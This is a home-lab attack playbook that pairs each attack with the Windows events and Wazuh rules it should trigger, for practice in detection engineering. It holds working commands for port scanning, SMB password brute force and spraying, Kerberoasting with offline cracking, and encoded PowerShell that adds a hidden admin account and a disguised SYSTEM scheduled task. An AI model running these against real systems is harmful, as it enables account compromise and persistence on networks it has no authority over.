# Attack playbook

Every attack runs from Kali against the lab only (10.10.10.0/24). Each section lists the commands, the evidence Windows should log, and the Wazuh rule that should fire.

**Before you start:** all VMs running, both agents show **Active** in Wazuh, and Kali has an IP in 10.10.10.0/24 (`ip a`).
**Take a screenshot** of the attack output and of the Wazuh alert for each step and save them in `screenshots/`.

| # | Attack | MITRE ATT&CK | Target | Expected Wazuh rule |
|---|---|---|---|---|
| 1 | Network scan | T1046 Network Service Discovery | DC01, WS01 | None by default (visibility gap, see below) |
| 2 | Password guessing (brute force) | T1110.001 | WS01 | 60122, 60204 (built-in), **100102** (custom) |
| 3 | Password spraying | T1110.003 | DC01 | **100101** (custom) |
| 4 | Kerberoasting | T1558.003 | DC01 | **100110** (custom) |
| 5 | Post-exploitation: encoded PowerShell, new admin account, scheduled task | T1059.001, T1136.001, T1098, T1053.005 | WS01 | **100120, 100140, 100130** (custom) + built-in account and task rules |

---

## 1. Network scan (T1046)

```bash
nmap -sV -Pn -p 53,88,135,139,389,445,3389 10.10.10.20 10.10.10.30 -oN scan.txt
```

**Expected:** DC01 shows DNS (53), Kerberos (88), LDAP (389) and SMB (445), which identifies it as a domain controller. WS01 shows SMB (445).

**Detection:** Wazuh agents read host logs, so an inbound port scan is **not** detected by default. This is a real visibility gap. Write it up in the README findings: closing it needs Windows Firewall logging or a network IDS such as Suricata.

## 2. Password guessing against one account (T1110.001)

```bash
printf '%s\n' Password1 Welcome1 Summer2026! Winter2026! Admin123 Qwerty123 \
  Password123 Letmein1 Colombo2026! Company123 Changeme1 > passwords.txt
nxc smb 10.10.10.30 -u j.perera -p passwords.txt
```

**Expected:** 11 failed logons. WS01 logs event **4625** for each one, with Kali's IP as the source.
**Wazuh:** built-in 60122 for each failure, 60204 for multiple failures, and custom **100102** (10+ failures for one account in 60 s).

## 3. Password spraying (T1110.003)

```bash
printf '%s\n' administrator j.perera s.fernando a.kumar m.jayasinghe n.silva svc_sql backup it.admin > users.txt
nxc smb 10.10.10.20 -u users.txt -p 'Spring2026!' --continue-on-success
```

**Expected:** eight accounts fail (two of them do not exist, which attackers often try) and **n.silva succeeds** (weak seasonal password). DC01 logs 4625 for each failure and **4624** for the successful logon from Kali's IP.
**Wazuh:** custom **100101** (failed logons for 5+ different accounts from one IP in 2 minutes).
**Investigation point:** a successful 4624 from the same IP straight after the spray means the account is compromised.

## 4. Kerberoasting (T1558.003)

Uses the account found in step 3.

```bash
impacket-GetUserSPNs soclab.local/n.silva:'Spring2026!' -dc-ip 10.10.10.20 -request -outputfile kerberoast.hash
printf '%s\n' Password1 Welcome1 SqlServer2026! > svc-words.txt
john --format=krb5tgs --wordlist=svc-words.txt kerberoast.hash
```

**Expected:** a service ticket for `svc_sql` is returned and cracked offline (the small wordlist stands in for a real attacker's list).
DC01 logs event **4769** with `Ticket Encryption Type 0x17` (RC4).
**Wazuh:** custom **100110**.

## 5. Post-exploitation on WS01 (T1059.001, T1136.001, T1098, T1053.005)

This simulates an attacker with hands-on access. On **WS01**, log in as `SOCLAB\Administrator`, open PowerShell and run:

```powershell
$cmd = 'whoami; net user support_tmp Lab@Pass2026! /add; net localgroup administrators support_tmp /add; schtasks /create /tn "OneDrive Updater" /tr "powershell.exe -w hidden -c whoami" /sc onlogon /ru SYSTEM /f'
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
powershell.exe -NoProfile -EncodedCommand $enc
```

**Expected:** Sysmon event 1 for each process, plus Security events **4720** (account created), **4732** (added to Administrators) and **4698** (scheduled task created).
**Wazuh:** custom **100120** (encoded PowerShell), **100140** (net user / localgroup add) and **100130** (schtasks /create), plus Wazuh's built-in account and group-change rules.

**Clean up afterwards:**

```powershell
net user support_tmp /delete
schtasks /delete /tn "OneDrive Updater" /f
```

---

## Finding alerts in Wazuh

Dashboard > **Threat Hunting** (or Security events) > filter `rule.groups: soclab` to see only the custom rules, or search `rule.id: 100110`.
Open an alert to see the full event fields. These are the evidence for the incident report.
